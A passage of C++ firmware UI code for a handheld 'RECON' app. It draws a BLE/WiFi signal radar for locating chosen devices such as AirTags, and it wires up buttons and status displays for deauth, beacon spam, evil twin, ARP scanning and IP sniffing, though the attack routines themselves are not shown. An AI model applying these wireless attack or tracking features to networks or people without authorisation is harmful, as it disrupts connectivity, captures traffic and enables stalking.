    else if (dev->is_smarttag) strncpy(ble_radar_target_type, "[SMARTTAG]", sizeof(ble_radar_target_type)-1);
    else if (dev->is_airtag) strncpy(ble_radar_target_type, "[AIRTAG]", sizeof(ble_radar_target_type)-1);
    else strncpy(ble_radar_target_type, "[BLE DEVICE]", sizeof(ble_radar_target_type)-1);

    open_ble_radar_overlay_common(dev->rssi, "[ BLE SIGNAL RADAR ]");
}

static void open_wifi_radar_overlay(const ReconWiFi* ap) {
    if (!ap) return;

    close_ble_radar_overlay();
    ble_radar_is_wifi = true;

    strncpy(ble_radar_target_mac, ap->bssid, sizeof(ble_radar_target_mac) - 1);
    strncpy(ble_radar_target_name, ap->ssid[0] ? ap->ssid : "<HIDDEN SSID>", sizeof(ble_radar_target_name) - 1);
    snprintf(ble_radar_target_type, sizeof(ble_radar_target_type), "[WIFI CH%d]", ap->channel);

    open_ble_radar_overlay_common(ap->rssi, "[ WIFI SIGNAL RADAR ]");
}

static void open_ble_radar_overlay_common(int initial_rssi, const char* title_txt) {

    snprintf(ble_radar_log_buf, sizeof(ble_radar_log_buf),
             "[SYS] RADAR LOCK INITIATED\n[SYS] TARGET: %s %s\n[SYS] TRACKING ACTIVE...\n",
             ble_radar_target_mac, ble_radar_target_type);

    ble_radar_overlay = lv_obj_create(scr);
    lv_obj_remove_style_all(ble_radar_overlay);
    lv_obj_set_size(ble_radar_overlay, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_style_bg_color(ble_radar_overlay, BG, 0);
    lv_obj_set_style_bg_opa(ble_radar_overlay, LV_OPA_COVER, 0);
    lv_obj_center(ble_radar_overlay);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t *tbar = lv_obj_create(ble_radar_overlay);
    lv_obj_remove_style_all(tbar);
    lv_obj_set_size(tbar, 320, 20);
    lv_obj_set_pos(tbar, 0, 0);
    lv_obj_set_style_bg_color(tbar, APP_DARK, 0);
    lv_obj_set_style_bg_opa(tbar, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(tbar, D, 0);
    lv_obj_set_style_border_width(tbar, 1, 0);
    lv_obj_set_style_border_side(tbar, LV_BORDER_SIDE_BOTTOM, 0);

    lv_obj_t *title = lv_label_create(tbar);
    lv_label_set_text(title, title_txt);
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &tembed_font_bold_14, 0);
    lv_obj_align(title, LV_ALIGN_LEFT_MID, 6, 0);

    lv_obj_t *info_box = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(info_box, 4, 24);
    lv_obj_set_size(info_box, 152, 62);
    lv_obj_set_style_bg_color(info_box, APP_DARK, 0);
    lv_obj_set_style_border_color(info_box, D, 0);
    lv_obj_set_style_border_width(info_box, 1, 0);
    lv_obj_set_style_radius(info_box, 0, 0);
    lv_obj_set_style_pad_all(info_box, 4, 0);

    ble_radar_lbl_name = lv_label_create(info_box);
    char name_line[64];
    snprintf(name_line, sizeof(name_line), "%s", ble_radar_target_name);
    lv_label_set_text(ble_radar_lbl_name, name_line);
    lv_obj_set_width(ble_radar_lbl_name, 142);
    lv_label_set_long_mode(ble_radar_lbl_name, LV_LABEL_LONG_CLIP);
    lv_obj_set_style_text_color(ble_radar_lbl_name, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_name, &tembed_font_bold_14, 0);
    lv_obj_set_pos(ble_radar_lbl_name, 0, 0);

    ble_radar_lbl_mac = lv_label_create(info_box);
    char mac_line[64];
    snprintf(mac_line, sizeof(mac_line), "%s\n%s", ble_radar_target_mac, ble_radar_target_type);
    lv_label_set_text(ble_radar_lbl_mac, mac_line);
    lv_obj_set_style_text_color(ble_radar_lbl_mac, D, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_mac, &tembed_font_bold_12, 0);
    lv_obj_set_pos(ble_radar_lbl_mac, 0, 18);

    ble_radar_lbl_dist = lv_label_create(ble_radar_overlay);
    lv_label_set_recolor(ble_radar_lbl_dist, true);
    lv_obj_set_style_text_font(ble_radar_lbl_dist, &tembed_font_bold_12, 0);
    lv_obj_set_style_text_color(ble_radar_lbl_dist, G, 0);
    lv_obj_set_pos(ble_radar_lbl_dist, 6, 92);
    lv_obj_set_width(ble_radar_lbl_dist, 150);

    ble_radar_bar_cont = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(ble_radar_bar_cont, 4, 114);
    lv_obj_set_size(ble_radar_bar_cont, 148, 22);
    lv_obj_set_style_bg_color(ble_radar_bar_cont, BG, 0);
    lv_obj_set_style_border_color(ble_radar_bar_cont, D, 0);
    lv_obj_set_style_border_width(ble_radar_bar_cont, 1, 0);
    lv_obj_set_style_radius(ble_radar_bar_cont, 0, 0);
    lv_obj_set_style_pad_all(ble_radar_bar_cont, 0, 0);

    ble_radar_bar_fill = lv_obj_create(ble_radar_bar_cont);
    lv_obj_set_pos(ble_radar_bar_fill, 0, 0);
    lv_obj_set_size(ble_radar_bar_fill, 10, 20);
    lv_obj_set_style_bg_color(ble_radar_bar_fill, lv_color_hex(PIPBOY_GREEN_DARK), 0);
    lv_obj_set_style_border_width(ble_radar_bar_fill, 0, 0);
    lv_obj_set_style_radius(ble_radar_bar_fill, 0, 0);

    ble_radar_lbl_bar_text = lv_label_create(ble_radar_bar_cont);
    lv_label_set_text(ble_radar_lbl_bar_text, "RSSI: -- dBm");
    lv_obj_set_style_text_color(ble_radar_lbl_bar_text, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_bar_text, &tembed_font_bold_12, 0);
    lv_obj_align(ble_radar_lbl_bar_text, LV_ALIGN_LEFT_MID, 6, 0);

    lv_obj_t *btn_close = tembed_make_btn(ble_radar_overlay, 148, 24, LV_SYMBOL_LEFT " BACK", [](lv_event_t *e){
        (void)e; close_ble_radar_overlay();
    });
    lv_obj_set_pos(btn_close, 4, 142);

    ble_radar_cont_log = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(ble_radar_cont_log, 160, 24);
    lv_obj_set_size(ble_radar_cont_log, 156, 142);
    lv_obj_set_style_bg_color(ble_radar_cont_log, BG, 0);
    lv_obj_set_style_border_color(ble_radar_cont_log, D, 0);
    lv_obj_set_style_border_width(ble_radar_cont_log, 1, 0);
    lv_obj_set_style_radius(ble_radar_cont_log, 0, 0);
    lv_obj_set_style_pad_all(ble_radar_cont_log, 3, 0);
    lv_obj_set_scroll_dir(ble_radar_cont_log, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(ble_radar_cont_log, LV_SCROLLBAR_MODE_AUTO);

    ble_radar_lbl_log = lv_label_create(ble_radar_cont_log);
    lv_label_set_recolor(ble_radar_lbl_log, true);
    lv_label_set_text(ble_radar_lbl_log, ble_radar_log_buf);
    lv_obj_set_style_text_color(ble_radar_lbl_log, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_log, &tembed_font_bold_12, 0);
    lv_obj_set_width(ble_radar_lbl_log, 146);
    lv_label_set_long_mode(ble_radar_lbl_log, LV_LABEL_LONG_WRAP);

    tembed_focus_obj(btn_close);
#else
    int y = SAFE_TOP + 5;

    lv_obj_t* title = lv_label_create(ble_radar_overlay);
    lv_label_set_text(title, title_txt);
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &lv_font_montserrat_20, 0);
    lv_obj_align(title, LV_ALIGN_TOP_MID, 0, y);

    y += 30;

    lv_obj_t* info_box = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(info_box, SAFE_LEFT + 5, y);
    lv_obj_set_size(info_box, 350, 58);
    lv_obj_set_style_bg_color(info_box, BG, 0);
    lv_obj_set_style_border_color(info_box, D, 0);
    lv_obj_set_style_border_width(info_box, 1, 0);
    lv_obj_set_style_radius(info_box, 0, 0);
    lv_obj_set_style_pad_all(info_box, 4, 0);

    ble_radar_lbl_name = lv_label_create(info_box);
    char name_line[64];
    snprintf(name_line, sizeof(name_line), "TARGET: %s", ble_radar_target_name);
    lv_label_set_text(ble_radar_lbl_name, name_line);
    lv_obj_set_style_text_color(ble_radar_lbl_name, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_name, &lv_font_montserrat_16, 0);
    lv_obj_align(ble_radar_lbl_name, LV_ALIGN_TOP_LEFT, 2, 2);

    ble_radar_lbl_mac = lv_label_create(info_box);
    char mac_line[64];
    snprintf(mac_line, sizeof(mac_line), "%s  %s", ble_radar_target_mac, ble_radar_target_type);
    lv_label_set_text(ble_radar_lbl_mac, mac_line);
    lv_obj_set_style_text_color(ble_radar_lbl_mac, D, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_mac, &lv_font_montserrat_14, 0);
    lv_obj_align(ble_radar_lbl_mac, LV_ALIGN_BOTTOM_LEFT, 2, -2);

    y += 64;

    ble_radar_lbl_dist = lv_label_create(ble_radar_overlay);
    lv_label_set_recolor(ble_radar_lbl_dist, true);
    lv_obj_set_style_text_font(ble_radar_lbl_dist, &lv_font_montserrat_16, 0);
    lv_obj_set_style_text_color(ble_radar_lbl_dist, G, 0);
    lv_obj_set_pos(ble_radar_lbl_dist, SAFE_LEFT + 5, y);

    y += 24;

    ble_radar_bar_cont = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(ble_radar_bar_cont, SAFE_LEFT + 5, y);
    lv_obj_set_size(ble_radar_bar_cont, 350, 32);
    lv_obj_set_style_bg_color(ble_radar_bar_cont, BG, 0);
    lv_obj_set_style_border_color(ble_radar_bar_cont, D, 0);
    lv_obj_set_style_border_width(ble_radar_bar_cont, 1, 0);
    lv_obj_set_style_radius(ble_radar_bar_cont, 0, 0);
    lv_obj_set_style_pad_all(ble_radar_bar_cont, 0, 0);

    ble_radar_bar_fill = lv_obj_create(ble_radar_bar_cont);
    lv_obj_set_pos(ble_radar_bar_fill, 0, 0);
    lv_obj_set_size(ble_radar_bar_fill, 10, 30);
    lv_obj_set_style_bg_color(ble_radar_bar_fill, lv_color_hex(PIPBOY_GREEN_DARK), 0);
    lv_obj_set_style_border_width(ble_radar_bar_fill, 0, 0);
    lv_obj_set_style_radius(ble_radar_bar_fill, 0, 0);

    ble_radar_lbl_bar_text = lv_label_create(ble_radar_bar_cont);
    lv_label_set_text(ble_radar_lbl_bar_text, "RSSI: -- dBm");
    lv_obj_set_style_text_color(ble_radar_lbl_bar_text, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_bar_text, &lv_font_montserrat_16, 0);
    lv_obj_align(ble_radar_lbl_bar_text, LV_ALIGN_LEFT_MID, 10, 0);

    y += 38;

    ble_radar_cont_log = lv_obj_create(ble_radar_overlay);
    lv_obj_set_pos(ble_radar_cont_log, SAFE_LEFT + 5, y);
    lv_obj_set_size(ble_radar_cont_log, 350, 185);
    lv_obj_set_style_bg_color(ble_radar_cont_log, BG, 0);
    lv_obj_set_style_border_color(ble_radar_cont_log, D, 0);
    lv_obj_set_style_border_width(ble_radar_cont_log, 1, 0);
    lv_obj_set_style_radius(ble_radar_cont_log, 0, 0);
    lv_obj_set_style_pad_all(ble_radar_cont_log, 4, 0);
    lv_obj_set_scroll_dir(ble_radar_cont_log, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(ble_radar_cont_log, LV_SCROLLBAR_MODE_AUTO);

    ble_radar_lbl_log = lv_label_create(ble_radar_cont_log);
    lv_label_set_recolor(ble_radar_lbl_log, true);
    lv_label_set_text(ble_radar_lbl_log, ble_radar_log_buf);
    lv_obj_set_style_text_color(ble_radar_lbl_log, G, 0);
    lv_obj_set_style_text_font(ble_radar_lbl_log, &lv_font_montserrat_14, 0);
    lv_obj_set_width(ble_radar_lbl_log, 330);
    lv_label_set_long_mode(ble_radar_lbl_log, LV_LABEL_LONG_WRAP);

    y += 192;

    lv_obj_t* btn_close = lv_button_create(ble_radar_overlay);
    lv_obj_set_size(btn_close, 180, 40);
    lv_obj_align(btn_close, LV_ALIGN_TOP_MID, 0, y);
    lv_obj_set_style_bg_color(btn_close, BG, 0);
    lv_obj_set_style_border_color(btn_close, D, 0);
    lv_obj_set_style_border_width(btn_close, 1, 0);
    lv_obj_set_style_radius(btn_close, 0, 0);
    lv_obj_add_event_cb(btn_close, [](lv_event_t* e){
        close_ble_radar_overlay();
    }, LV_EVENT_CLICKED, nullptr);

    lv_obj_t* lbl_close = lv_label_create(btn_close);
    lv_label_set_text(lbl_close, LV_SYMBOL_LEFT " [ BACK ]");
    lv_obj_set_style_text_color(lbl_close, G, 0);
    lv_obj_set_style_text_font(lbl_close, &lv_font_montserrat_16, 0);
    lv_obj_center(lbl_close);
#endif

    update_ble_radar_ui(initial_rssi);

    ble_radar_timer = lv_timer_create(ble_radar_timer_cb, 1000, nullptr);
}

static void show_ble_device_select_modal(void) {
    int bc = recon_ble_count();
    int wc = recon_wifi_count();
    if (bc == 0 && wc == 0) return;

    if (bc == 1 && wc == 0) {
        open_ble_radar_overlay(recon_get_ble(0));
        return;
    }
    if (wc == 1 && bc == 0) {
        open_wifi_radar_overlay(recon_get_wifi(0));
        return;
    }

    if (ble_select_modal) {
        lv_obj_delete(ble_select_modal);
        ble_select_modal = nullptr;
    }

    ble_select_modal = lv_obj_create(scr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(ble_select_modal, 308, 158);
    lv_obj_set_style_pad_all(ble_select_modal, 4, 0);
#else
    lv_obj_set_size(ble_select_modal, 360, 410);
#endif
    lv_obj_center(ble_select_modal);
    lv_obj_set_style_bg_color(ble_select_modal, BG, 0);
    lv_obj_set_style_border_color(ble_select_modal, G, 0);
    lv_obj_set_style_border_width(ble_select_modal, 1, 0);
    lv_obj_set_style_radius(ble_select_modal, 0, 0);

    lv_obj_t* lbl_t = lv_label_create(ble_select_modal);
    lv_label_set_text(lbl_t, "[ SELECT TARGET DEVICE ]");
    lv_obj_set_style_text_color(lbl_t, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_style_text_font(lbl_t, &tembed_font_bold_14, 0);
    lv_obj_align(lbl_t, LV_ALIGN_TOP_MID, 0, 2);

    lv_obj_t* list = lv_list_create(ble_select_modal);
    lv_obj_set_size(list, 296, 108);
    lv_obj_align(list, LV_ALIGN_TOP_MID, 0, 18);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_t* first_item = nullptr;
#else
    lv_obj_set_style_text_font(lbl_t, &lv_font_montserrat_18, 0);
    lv_obj_align(lbl_t, LV_ALIGN_TOP_MID, 0, 8);

    lv_obj_t* list = lv_list_create(ble_select_modal);
    lv_obj_set_size(list, 340, 290);
    lv_obj_align(list, LV_ALIGN_TOP_MID, 0, 40);
#endif
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_color(list, D, 0);
    lv_obj_set_style_border_width(list, 1, 0);
    lv_obj_set_style_radius(list, 0, 0);

    for (int i = 0; i < bc; i++) {
        const BleDevice* d = recon_get_ble(i);
        if (!d) continue;

        char btn_txt[128];
        const char* type_tag = "";
        if (d->is_meshtastic) type_tag = "(Meshtastic)";
        else if (d->is_meshcore) type_tag = "(MeshCore)";
        else if (d->is_flipper) type_tag = "(Flipper)";
        else if (d->is_camera) type_tag = d->camera_type[0] ? d->camera_type : "(Camera)";
        else if (d->is_smarttag) type_tag = "(SmartTag)";
        else if (d->is_airtag) type_tag = "(AirTag)";

        snprintf(btn_txt, sizeof(btn_txt), "%02d. %s [%ddBm] %s",
            i + 1, d->name[0] ? d->name : d->mac, d->rssi, type_tag);

        lv_obj_t* btn = lv_list_add_button(list, LV_SYMBOL_BLUETOOTH, btn_txt);
        lv_obj_set_user_data(btn, (void*)(intptr_t)i);
        lv_obj_set_style_bg_color(btn, BG, 0);
        lv_obj_set_style_border_color(btn, D, 0);
        lv_obj_set_style_border_width(btn, 1, 0);
        lv_obj_set_style_radius(btn, 0, 0);
        lv_obj_set_style_text_color(btn, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 26);
        lv_obj_set_style_pad_ver(btn, 2, 0);
        lv_obj_set_style_text_font(btn, &tembed_font_bold_12, 0);
        tembed_style_focus(btn);
        if (!first_item) first_item = btn;
#else
        lv_obj_set_style_text_font(btn, &lv_font_montserrat_14, 0);
#endif
        lv_obj_add_event_cb(btn, [](lv_event_t* e){
            lv_obj_t* target = lv_event_get_target_obj(e);
            int idx = (int)(intptr_t)lv_obj_get_user_data(target);
            if (ble_select_modal) {
                lv_obj_delete(ble_select_modal);
                ble_select_modal = nullptr;
            }
            const BleDevice* selected_dev = recon_get_ble(idx);
            if (selected_dev) {
                open_ble_radar_overlay(selected_dev);
            }
        }, LV_EVENT_CLICKED, nullptr);
    }

    for (int i = 0; i < wc; i++) {
        const ReconWiFi* ap = recon_get_wifi(i);
        if (!ap) continue;

        char btn_txt[128];
        snprintf(btn_txt, sizeof(btn_txt), "%02d. %s [%ddBm] (CH%d)",
            i + 1, ap->ssid[0] ? ap->ssid : ap->bssid, ap->rssi, ap->channel);

        lv_obj_t* btn = lv_list_add_button(list, LV_SYMBOL_WIFI, btn_txt);
        lv_obj_set_user_data(btn, (void*)(intptr_t)(0x10000 | i));
        lv_obj_set_style_bg_color(btn, BG, 0);
        lv_obj_set_style_border_color(btn, D, 0);
        lv_obj_set_style_border_width(btn, 1, 0);
        lv_obj_set_style_radius(btn, 0, 0);
        lv_obj_set_style_text_color(btn, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 26);
        lv_obj_set_style_pad_ver(btn, 2, 0);
        lv_obj_set_style_text_font(btn, &tembed_font_bold_12, 0);
        tembed_style_focus(btn);
        if (!first_item) first_item = btn;
#else
        lv_obj_set_style_text_font(btn, &lv_font_montserrat_14, 0);
#endif
        lv_obj_add_event_cb(btn, [](lv_event_t* e){
            lv_obj_t* target = lv_event_get_target_obj(e);
            int raw = (int)(intptr_t)lv_obj_get_user_data(target);
            int idx = raw & 0xFFFF;
            if (ble_select_modal) {
                lv_obj_delete(ble_select_modal);
                ble_select_modal = nullptr;
            }
            const ReconWiFi* selected_ap = recon_get_wifi(idx);
            if (selected_ap) {
                open_wifi_radar_overlay(selected_ap);
            }
        }, LV_EVENT_CLICKED, nullptr);
    }

    lv_obj_t* btn_cancel = lv_button_create(ble_select_modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(btn_cancel, 120, 22);
    lv_obj_align(btn_cancel, LV_ALIGN_BOTTOM_MID, 0, -2);
    tembed_style_focus(btn_cancel);
#else
    lv_obj_set_size(btn_cancel, 140, 36);
    lv_obj_align(btn_cancel, LV_ALIGN_BOTTOM_MID, 0, -8);
#endif
    lv_obj_set_style_bg_color(btn_cancel, BG, 0);
    lv_obj_set_style_border_color(btn_cancel, D, 0);
    lv_obj_set_style_border_width(btn_cancel, 1, 0);
    lv_obj_set_style_radius(btn_cancel, 0, 0);
    lv_obj_add_event_cb(btn_cancel, [](lv_event_t* e){
        if (ble_select_modal) {
            lv_obj_delete(ble_select_modal);
            ble_select_modal = nullptr;
        }
    }, LV_EVENT_CLICKED, nullptr);

    lv_obj_t* lbl_c = lv_label_create(btn_cancel);
    lv_label_set_text(lbl_c, "[ CANCEL ]");
    lv_obj_set_style_text_color(lbl_c, G, 0);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_style_text_font(lbl_c, &tembed_font_bold_12, 0);
    lv_obj_center(lbl_c);
    tembed_focus_obj(first_item ? first_item : btn_cancel);
#else
    lv_obj_set_style_text_font(lbl_c, &lv_font_montserrat_14, 0);
    lv_obj_center(lbl_c);
#endif
}

void recon_app_create(lv_obj_t *parent) {
    load_custom_coords();
    scr = lv_obj_create(parent);
    lv_obj_remove_style_all(scr);
    lv_obj_set_size(scr, SCREEN_WIDTH, SCREEN_HEIGHT);
    lv_obj_set_style_bg_color(scr, BG, 0);
    lv_obj_set_style_bg_opa(scr, LV_OPA_COVER, 0);
    lv_obj_center(scr);

#ifdef ARDUINO_T_EMBED_CC1101
    tembed_make_topbar(scr, "[ RECON ]", &lbl_status);
    if (lbl_status) {
        lv_label_set_text(lbl_status, "READY");
        lv_obj_set_style_text_color(lbl_status, G, 0);
    }

    lv_obj_t *left = lv_obj_create(scr);
    lv_obj_remove_style_all(left);
    lv_obj_set_size(left, 128, 144);
    lv_obj_set_pos(left, 4, 22);
    lv_obj_set_flex_flow(left, LV_FLEX_FLOW_ROW_WRAP);
    lv_obj_set_style_pad_all(left, 2, 0);
    lv_obj_set_style_pad_row(left, 3, 0);
    lv_obj_set_style_pad_column(left, 3, 0);
    lv_obj_set_scroll_dir(left, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(left, LV_SCROLLBAR_MODE_OFF);

    lv_obj_t *btn_wifi = tembed_make_btn(left, 58, 24, "WiFi", wifi_scan_cb);
    tembed_make_btn(left, 58, 24, "BLE", ble_scan_cb);
    tembed_make_btn(left, 58, 24, "STOP", stop_cb);
    tembed_make_btn(left, 58, 24, "RADAR", [](lv_event_t *e){
        (void)e;
        if (recon_ble_count() > 0 || recon_wifi_count() > 0) {
            show_ble_device_select_modal();
        } else if (lbl_results) {
            lv_label_set_text(lbl_results, "Scan WiFi or BLE first.");
        }
    });
    tembed_make_btn(left, 58, 24, "DEAUTH", deauth_btn_cb);
    tembed_make_btn(left, 58, 24, "BEACON", beacon_btn_cb);
    tembed_make_btn(left, 58, 24, "EVIL T", evil_twin_btn_cb);
    tembed_make_btn(left, 58, 24, "ARP", arp_btn_cb);
    tembed_make_btn(left, 58, 24, "REC", rec_btn_cb);
    tembed_make_btn(left, 58, 24, "WHISP", whisper_btn_cb);
    tembed_make_btn(left, 58, 24, "LED", led_ctrl_btn_cb);
    tembed_make_btn(left, 119, 24, "IP TRC", ip_trc_btn_cb);

    cont_results = lv_obj_create(scr);
    lv_obj_set_pos(cont_results, 136, 22);
    lv_obj_set_size(cont_results, 180, 144);
    lv_obj_set_style_bg_color(cont_results, BG, 0);
    lv_obj_set_style_border_color(cont_results, D, 0);
    lv_obj_set_style_border_width(cont_results, 1, 0);
    lv_obj_set_style_radius(cont_results, 0, 0);
    lv_obj_set_style_pad_all(cont_results, 3, 0);
    lv_obj_set_scroll_dir(cont_results, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(cont_results, LV_SCROLLBAR_MODE_AUTO);

    lbl_results = lv_label_create(cont_results);
    lv_label_set_recolor(lbl_results, true);
    lv_label_set_text(lbl_results, "Select WiFi or BLE to scan.\nPress RADAR to track signal.");
    lv_obj_set_style_text_color(lbl_results, D, 0);
    lv_obj_set_style_text_font(lbl_results, &tembed_font_bold_12, 0);
    lv_obj_set_width(lbl_results, 170);
    lv_label_set_long_mode(lbl_results, LV_LABEL_LONG_WRAP);

    tembed_focus_obj(btn_wifi);
#else
    int x = SAFE_LEFT + 5, y = SAFE_TOP;
    int bw = 113, bh = 48;

    lv_obj_t *title = lv_label_create(scr);
    lv_label_set_text(title, "[ RECON ]");
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &lv_font_montserrat_20, 0);
    lv_obj_align(title, LV_ALIGN_TOP_MID, 0, y);

    y += 25;
    lbl_status = lv_label_create(scr);
    lv_label_set_text(lbl_status, "READY");
    lv_obj_set_style_text_color(lbl_status, G, 0);
    lv_obj_set_style_text_font(lbl_status, &lv_font_montserrat_18, 0);
    lv_obj_set_pos(lbl_status, x, y);

    y += 22;

    make_btn(scr, x, y, bw, bh, LV_SYMBOL_WIFI " WiFi", wifi_scan_cb);
    make_btn(scr, x+bw+7, y, bw, bh, LV_SYMBOL_BLUETOOTH " BLE", ble_scan_cb);
    make_btn(scr, x+2*(bw+7), y, bw, bh, LV_SYMBOL_CLOSE " STOP", stop_cb);

    y += bh + 7;

    make_btn(scr, x, y, bw, bh, "DEAUTH", deauth_btn_cb);
    make_btn(scr, x+bw+7, y, bw, bh, "BEACON", beacon_btn_cb);
    make_btn(scr, x+2*(bw+7), y, bw, bh, "EVIL T", evil_twin_btn_cb);

    y += bh + 7;
    make_btn(scr, x, y, bw, bh, "ARP", arp_btn_cb);
    make_btn(scr, x+bw+7, y, bw, bh, "ADS-B", adsb_btn_cb);
    lv_obj_t* rec_btn = make_btn(scr, x+2*(bw+7), y, bw, bh, "#FF0000 " LV_SYMBOL_BULLET "# REC", rec_btn_cb);
    lv_obj_t* rec_lbl = lv_obj_get_child(rec_btn, 0);
    if (rec_lbl) {
        lv_label_set_recolor(rec_lbl, true);
    }

    y += bh + 7;
    make_btn(scr, x, y, 115, bh, LV_SYMBOL_BLUETOOTH " WHISPER", whisper_btn_cb);
    make_btn(scr, x+120, y, 115, bh, LV_SYMBOL_KEYBOARD " LED CTRL", led_ctrl_btn_cb);
    make_btn(scr, x+240, y, 113, bh, LV_SYMBOL_WARNING " IP TRC", ip_trc_btn_cb);

    y += bh + 10;
    cont_results = lv_obj_create(scr);
    lv_obj_set_pos(cont_results, x, y);
    lv_obj_set_size(cont_results, 360, 160);
    lv_obj_set_style_bg_color(cont_results, BG, 0);
    lv_obj_set_style_border_color(cont_results, D, 0);
    lv_obj_set_style_border_width(cont_results, 1, 0);
    lv_obj_set_style_pad_all(cont_results, 4, 0);
    lv_obj_set_scroll_dir(cont_results, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(cont_results, LV_SCROLLBAR_MODE_AUTO);
    lv_obj_add_flag(cont_results, LV_OBJ_FLAG_CLICKABLE);

    lbl_results = lv_label_create(cont_results);
    lv_label_set_recolor(lbl_results, true);
    lv_label_set_text(lbl_results, "Tap WiFi or BLE to scan\n\nTap terminal to select BLE device for Signal Radar!");
    lv_obj_set_style_text_color(lbl_results, D, 0);
    lv_obj_set_style_text_font(lbl_results, &lv_font_montserrat_16, 0);
    lv_obj_set_width(lbl_results, 335);
    lv_label_set_long_mode(lbl_results, LV_LABEL_LONG_WRAP);
    lv_obj_add_flag(lbl_results, LV_OBJ_FLAG_CLICKABLE);

    auto result_click_handler = [](lv_event_t* e){
        if (recon_ble_count() > 0 || recon_wifi_count() > 0) {
            show_ble_device_select_modal();
        }
    };
    lv_obj_add_event_cb(cont_results, result_click_handler, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(lbl_results, result_click_handler, LV_EVENT_CLICKED, nullptr);
#endif
}

void recon_app_update(void) {
    if (!scr || !lbl_status || !lbl_results) return;

    if (ble_radar_overlay) return;

    if (deauth_radar_overlay) {
        deauth_radar_update_overlay();
        return;
    }

    if (audio_rec_is_recording()) {
        const char* fname = audio_rec_get_filename();
        if (strncmp(fname, "/recordings/", 12) == 0) fname += 12;
        char b[64];
        snprintf(b, sizeof(b), "REC: %s", fname);
        lv_label_set_text(lbl_status, b);
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF0000), 0);
    } else if (recon_is_scanning() || recon_is_arp_scanning()) {
        const char* arp_msg = recon_is_arp_waiting_wifi() ? "ARP: Connecting..." : "ARP SCANNING...";
        lv_label_set_text(lbl_status, recon_is_arp_scanning() ? arp_msg : "SCANNING...");
        lv_obj_set_style_text_color(lbl_status, G, 0);
    } else if (recon_is_deauthing()) {
        lv_label_set_text(lbl_status, "DEAUTH ACTIVE");
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF3300), 0);
        return;
    } else if (recon_is_deauth_detecting()) {
        int count = recon_deauth_detect_count();
        if (count > 0) {
            lv_label_set_text(lbl_status, "Deauth detected");
            lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF9900), 0);
        } else {
            lv_label_set_text(lbl_status, "DEAUTH DETECTING...");
            lv_obj_set_style_text_color(lbl_status, G, 0);
        }
    } else if (recon_is_beacon_spamming()) {
        char b[48];
        snprintf(b, sizeof(b), "BEACON SPAMMING: %d SSIDs", recon_beacon_active_count());
        lv_label_set_text(lbl_status, b);
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF9900), 0);
    } else if (recon_is_ip_sniffing()) {
        char b[48];
        snprintf(b, sizeof(b), "SNIFFING: %s", recon_sniff_target_ip());
        lv_label_set_text(lbl_status, b);
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF9900), 0);
    } else if (recon_is_adsb_tracking()) {
        char b[48];
        snprintf(b, sizeof(b), "ADS-B: %s", recon_get_adsb_status());
        lv_label_set_text(lbl_status, b);
        lv_obj_set_style_text_color(lbl_status, G, 0);
    } else if (recon_is_evil_twin()) {
        lv_label_set_text(lbl_status, "EVIL TWIN ACTIVE");
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF3300), 0);
    } else {
        if (recon_wifi_count() > 0 || recon_ble_count() > 0) {
            char b[32]; snprintf(b, sizeof(b), "DONE: %d WiFi, %d BLE",
                recon_wifi_count(), recon_ble_count());
            lv_label_set_text(lbl_status, b);
        } else {
            lv_label_set_text(lbl_status, "READY");
        }
        lv_obj_set_style_text_color(lbl_status, G, 0);
    }

    char buf[1024] = "";
    int pos = 0;
    int wc = recon_wifi_count();
    int bc = recon_ble_count();

    if (recon_is_arp_scanning()) {
        arp_scan_was_running = true;
    } else if (arp_scan_was_running) {
        arp_scan_was_running = false;

        if (!grp_overlay) {
            int ac = recon_arp_count();
            if (ac > 0) {
                arp_btn_cb(nullptr);
            } else {
                if (lbl_status) lv_label_set_text(lbl_status, "ARP: NO HOSTS FOUND");
                lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF9900), 0);
            }
        }
    }

    if (recon_is_ip_sniffing()) {
        int uc = recon_sniff_unique_ip_count();
        pos += snprintf(buf+pos, sizeof(buf)-pos, "[ SNIFF: %s ]\n", recon_sniff_target_ip());
        pos += snprintf(buf+pos, sizeof(buf)-pos, "PCAP -> SD:/traffic/\n\n");
        if (uc == 0) {
            pos += snprintf(buf+pos, sizeof(buf)-pos, "Waiting for packets...\n");
        } else {
